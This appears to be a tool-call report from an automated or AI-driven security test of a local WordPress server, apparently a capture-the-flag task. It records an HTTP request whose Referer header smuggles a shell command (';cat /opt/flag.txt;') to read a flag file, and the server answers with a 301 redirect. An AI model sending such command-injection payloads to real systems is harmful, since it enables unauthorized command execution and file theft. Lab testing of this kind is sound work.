# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: header_injection_referer_cmd
- **Call ID**: 3EsXn1m9aeiQjpMkFaWVxRvmX6M

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    User-Agent: Mozilla/5.0
    Referer: ;cat /opt/flag.txt;
    X-Forwarded-For: 127.0.0.1
    Cookie: test=1
https: auto
method: GET
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (140 bytes):
GET / HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0
Referer: ;cat /opt/flag.txt;
X-Forwarded-For: 127.0.0.1
Cookie: test=1


[info] remote 127.0.0.1:32905 is open
[info] dns: 184ns, connect: 168.197µs, server: 37.589439ms, total: 38.455575ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:140] saved to /home/djx/yakit-projects/temp/http-request-118983847.txt
[info] response packet [size:243] saved to /home/djx/yakit-projects/temp/http-response-3859797140.txt
[info] response packet (243 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 01:26:54 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
